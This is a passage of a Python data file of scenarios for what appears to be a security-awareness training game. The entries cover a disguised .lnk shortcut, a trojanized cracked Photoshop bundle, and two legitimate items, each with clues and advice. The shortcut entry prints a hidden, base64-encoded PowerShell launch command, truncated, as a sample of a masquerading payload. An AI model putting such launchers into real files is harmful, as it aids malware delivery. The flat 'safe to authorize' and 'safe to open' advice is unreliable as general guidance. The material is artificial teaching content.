            "• Portfolio_Work_Samples.pdf.lnk (Windows Shortcut File, 2 KB)\n\n"
            "Shortcut Target Properties:\n"
            "`C:\\Windows\\System32\\cmd.exe /c powershell -windowstyle hidden -enc JABjAGwAaQBlAG4AdAA...`\n\n"
            "The shortcut displays a standard PDF icon in Windows Explorer."
        ),
        "meta": {
            "file_name": "Portfolio_Work_Samples.pdf.lnk",
            "extension": ".pdf.lnk",
            "technique": "LNK Shortcut Masquerading (MITRE ATT&CK T1204.001)",
            "highlight": "Windows shortcut file (.lnk) disguised as a PDF that launches hidden PowerShell execution"
        },
        "is_threat": True,
        "threat_type": "Weaponized Windows Shortcut (.lnk payload)",
        "what_this_means": "A sneaky malware vector. The file looks like a PDF, but it is actually a Windows Shortcut file (.lnk). Double-clicking it launches a hidden PowerShell command that executes malicious code in memory.",
        "clues_to_spot": [
            "The file is a Shortcut (.lnk) disguised with a PDF icon",
            "Examining shortcut properties reveals it launches `cmd.exe` and `powershell.exe`",
            "Extremely tiny file size (2 KB is a shortcut pointer, not a real document)"
        ],
        "how_to_stay_safe": "Never open `.lnk` shortcut files received in email archives. Real documents never need a Windows shortcut file to open.",
        "recommended_action": "Report Threat"
    },
    {
        "id": "FILE_HARD_05",
        "category": "files_oauth",
        "difficulty": "Hard",
        "personas": ["Working Professional"],
        "type": "OAuth Consent Prompt",
        "title": "GitHub for Jira Integration with Verified Publisher (Legitimate)",
        "sender_display": "Atlassian Cloud Permissions Screen",
        "sender_raw": "Developer: GitHub, Inc. (Verified Atlassian Marketplace Partner)",
        "subject": "OAuth Permission Prompt: Connect GitHub to Jira",
        "content": (
            "GitHub for Jira is requesting permission to access your Jira workspace:\n\n"
            "Requested Scopes:\n"
            "• Read and update Jira issue transition states when GitHub pull requests are merged\n"
            "• Display linked commits and pull request status on Jira issue detail cards\n\n"
            "Developer: GitHub, Inc. (Verified Enterprise Partner)\n"
            "Security Assessment: Atlassian Cloud Security Approved\n\n"
            "[Cancel]    [Authorize]"
        ),
        "meta": {
            "app_name": "GitHub for Jira",
            "scopes": ["jira:read", "jira:write:issue"],
            "publisher_status": "Verified Marketplace Partner (GitHub, Inc.)",
            "highlight": "Legitimate enterprise developer integration strictly scoped to pull request issue transitions"
        },
        "is_threat": False,
        "threat_type": "Legitimate Developer Integration",
        "what_this_means": "An authentic enterprise integration between GitHub and Atlassian Jira. It has been audited by Atlassian Cloud Security and its scopes are strictly limited to updating issue statuses when pull requests merge.",
        "clues_to_spot": [
            "Verified enterprise partner in the official Atlassian Marketplace",
            "Scopes match the advertised features (syncing commit and PR status to Jira cards)",
            "Audited and approved under Atlassian's Cloud Security program"
        ],
        "how_to_stay_safe": "Integrations from major verified developer platforms within official enterprise marketplaces with targeted scopes are safe to authorize.",
        "recommended_action": "Safe / Trust It"
    },
    {
        "id": "FILE_HARD_06",
        "category": "files_oauth",
        "difficulty": "Hard",
        "personas": ["Everyday User / Senior", "College Student"],
        "type": "File Download",
        "title": "Pirated Adobe Photoshop Installer with Trojanized Setup.exe",
        "sender_display": "Torrent / Free Software Download Site",
        "sender_raw": "Archive: Adobe_Photoshop_2024_PreActivated_Crack.zip",
        "subject": "File Inspection: Cracked Software Archive",
        "content": (
            "Archive: Adobe_Photoshop_2024_PreActivated_Crack.zip (Size: 1.8 GB)\n\n"
            "Extracted Contents:\n"
            "1. Instructions.txt (3 KB)\n"
            "2. Setup.exe (Size: 1.8 GB)\n"
            "3. Crack_Activation_Patch.dll (Size: 4.2 MB)\n\n"
            "Digital Signature of Setup.exe: None / Self-Signed Certificate by 'Unknown_Dev'\n"
            "VirusTotal Scan: 42/72 security engines detect Win32/LummaC2.Stealer"
        ),
        "meta": {
            "file_name": "Setup.exe",
            "extension": ".exe",
            "detection": "42/72 engines flag as Lumma InfoStealer",
            "highlight": "Cracked / pirated software bundle infected with an infostealer trojan"
        },
        "is_threat": True,
        "threat_type": "Trojanized Pirated Software (Lumma Stealer)",
        "what_this_means": "A classic pirated software trojan. Cybercriminals upload 'cracked' software bundles to pirate sites. When you run the setup, it installs the Lumma infostealer to exfiltrate all your saved browser passwords, session cookies, and crypto keys.",
        "clues_to_spot": [
            "Downloaded from an unauthorized pirated software repository",
            "Unsigned or self-signed certificate by an unknown entity",
            "Security engines flag the activation patch as malware"
        ],
        "how_to_stay_safe": "Never download 'cracked' or 'pre-activated' software. Pirated installers are one of the most common ways computers are infected with infostealers and ransomware.",
        "recommended_action": "Report Threat"
    },
    {
        "id": "FILE_HARD_07",
        "category": "files_oauth",
        "difficulty": "Hard",
        "personas": ["Working Professional"],
        "type": "File Download",
        "title": "Palo Alto Networks Security Advisory PDF from Official Portal (Legitimate)",
        "sender_display": "Palo Alto Networks Security Advisory Portal",
        "sender_raw": "https://security.paloaltonetworks.com/PAN-SA-2024-0015.pdf",
        "subject": "File Inspection: Security Advisory Bulletin",
        "content": (
            "File Name: PAN-SA-2024-0015.pdf\n"
            "File Type: Portable Document Format (.pdf)\n"
            "File Size: 180 KB\n"
            "Source URL: https://security.paloaltonetworks.com/PAN-SA-2024-0015.pdf\n"
            "Digital Signature: Valid SHA-256 certificate issued to Palo Alto Networks, Inc."
        ),
        "meta": {
            "file_name": "PAN-SA-2024-0015.pdf",
            "extension": ".pdf",
            "type": "Legitimate vulnerability advisory",
            "domain": "paloaltonetworks.com",
            "highlight": "Authentic vendor security bulletin with valid digital certificate"
        },
        "is_threat": False,
        "threat_type": "Legitimate Security Advisory Document",
        "what_this_means": "An authentic vulnerability advisory bulletin downloaded directly from the official Palo Alto Networks security portal. It has a single clean PDF extension and valid digital certificate.",
        "clues_to_spot": [
            "Downloaded directly from the authentic vendor security domain (paloaltonetworks.com)",
            "Single .pdf extension with normal bulletin file size",
            "Valid digital certificate from the genuine vendor"
        ],
        "how_to_stay_safe": "Security advisories downloaded directly from official vendor portals are safe to open.",
        "recommended_action": "Safe / Trust It"
    }
]

# Total Scenario Count:
# Section 1 (Inbox): 7 Easy + 7 Medium + 7 Hard = 21
# Section 2 (Chat): 7 Easy + 7 Medium + 7 Hard = 21
# Section 3 (Files & OAuth): 7 Easy + 7 Medium + 7 Hard = 21
# Grand Total = 63 Scenarios!
